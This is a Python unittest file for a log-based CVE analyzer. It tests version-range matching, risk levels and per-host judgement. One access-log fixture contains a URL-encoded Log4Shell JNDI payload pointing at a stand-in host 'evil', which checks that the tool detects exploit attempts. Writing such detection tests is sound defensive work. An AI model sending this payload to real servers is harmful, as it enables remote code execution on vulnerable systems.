import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent / "src" / "engines"))
from cve_analyzer import CVEDatabase, LogCVECorrelator, _version_key, is_affected  # noqa: E402

HEAD = "Apr  6 09:00:00 {} {}"


class CveTest(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.dir = Path(folder.name)
        self.db = CVEDatabase(folder.name)

    def scan(self, *lines):
        log = self.dir / "test.log"
        log.write_text("\n".join(HEAD.format("web1", x) for x in lines), encoding="utf-8")
        return LogCVECorrelator(self.db).analyze_log_file(str(log))

    def ids(self, result, status="AFFECTED"):
        return {v["cve_id"] for v in result["potential_vulnerabilities"] if v["status"] == status}

    def test_version_ranges(self):
        sudo = "1.8.2 <1.8.32, 1.9.0 <1.9.5p2"
        for version, expected in [("1.8.1", False), ("1.8.2", True), ("1.8.31p2", True), ("1.8.32", False), ("1.9.0", True),
                                  ("1.9.5", True), ("1.9.5p1", True), ("1.9.5p2", False), ("1.9.10", False), ("", None)]:
            self.assertIs(is_affected(version, sudo), expected, version)
        self.assertIs(is_affected("9.10", "<9.3p2"), False)  # 10 is newer than 3
        self.assertIs(is_affected("4.11", "4.11.0 <4.11.13"), True)
        self.assertIs(is_affected("1.0", ""), None)

    def test_every_stored_range_is_readable(self):
        for cve in self.db.get_all_cves():
            for part in filter(None, cve["affected_versions"].split(",")):
                first, _, fixed = part.partition("<")
                self.assertTrue(fixed, cve["cve_id"])
                if first.strip():
                    self.assertLess(_version_key(first.strip()), _version_key(fixed.strip()), cve["cve_id"])

    def test_patched_and_vulnerable_versions(self):
        patched = self.scan("sshd[1]: Server version OpenSSH_9.9p1", "app: nginx/1.27.0 started")
        self.assertEqual((self.ids(patched), patched["risk_summary"]["risk_level"]), (set(), "LOW"))
        old = self.scan("sshd[1]: Server version OpenSSH_9.1p1", "app: nginx/1.24.0 started", "app: loaded log4j-core-2.14.1.jar",
                        "smbd[4]: smbd version 4.11.6 started")
        self.assertEqual(self.ids(old), {"CVE-2023-38408", "CVE-2023-25136", "CVE-2023-44487", "CVE-2021-44228",
                                         "CVE-2021-45046", "CVE-2020-1472"})
        self.assertEqual(old["risk_summary"]["risk_level"], "CRITICAL")

    def test_unknown_version_is_reported_not_guessed(self):
        r = self.scan("sshd[1]: Accepted publickey for alice from 10.1.1.5 port 1 ssh2",
                      "sshd[1]: Unable to negotiate: no matching key exchange method found")
        self.assertEqual((r["potential_vulnerabilities"], r["risk_summary"]["risk_score"]), ([], 0))
        self.assertEqual({n["software"] for n in r["not_checked"]}, {"openssh"})

    def test_distribution_packages_need_a_check(self):
        r = self.scan("sshd[1]: Local version string SSH-2.0-OpenSSH_8.4p1 Debian-5+deb11u3",
                      "kernel: Linux version 5.15.0-91-generic (buildd@lcy02) #101-Ubuntu SMP")
        self.assertEqual(self.ids(r), set())
        self.assertEqual(self.ids(r, "CHECK"), {"CVE-2023-38408", "CVE-2022-0847"})
        self.assertEqual(r["risk_summary"]["risk_level"], "MEDIUM")

    def test_upgrade_and_remote_versions(self):
        upgraded = self.scan("sshd[1]: Server version OpenSSH_8.0p1", "sshd[2]: Server version OpenSSH_9.9p1",
                             "sshd[3]: Remote protocol version 2.0, remote software version OpenSSH_7.4")
        self.assertEqual(self.ids(upgraded), set())
        self.assertEqual(upgraded["detected_software"][0]["version"], "9.9p1")

    def test_servers_are_judged_separately(self):
        log = self.dir / "two.log"
        log.write_text(HEAD.format("old", "sshd[1]: OpenSSH_8.0p1\n") + HEAD.format("new", "sshd[1]: OpenSSH_9.9p1\n"))
        r = LogCVECorrelator(self.db).analyze_log_file(str(log))
        self.assertEqual({v["hostname"] for v in r["potential_vulnerabilities"]}, {"old"})

    def test_log4shell_attempt_is_not_proof_of_log4j(self):
        log = self.dir / "access.log"
        log.write_text('1.2.3.4 - - [06/Apr/2026:10:00:00 +0000] "GET /?x=%24%7Bjndi:ldap://evil/a%7D HTTP/1.1" 404 1 "-" "nginx/1.0"\n')
        r = LogCVECorrelator(self.db).analyze_log_file(str(log))
        self.assertEqual((r["detected_software"], len(r["log4shell_indicators"])), ([], 1))
        self.assertEqual(r["risk_summary"]["risk_level"], "HIGH")

    def test_old_databases_get_corrected_ranges(self):
        with sqlite3.connect(self.db.db_path) as conn:
            conn.execute("UPDATE cves SET affected_versions = '<0.120' WHERE cve_id = 'CVE-2021-4034'")
        conn.close()
        self.assertEqual(CVEDatabase(str(self.dir)).search_cve("polkit")[0]["affected_versions"], "<121")


if __name__ == "__main__":
    unittest.main()
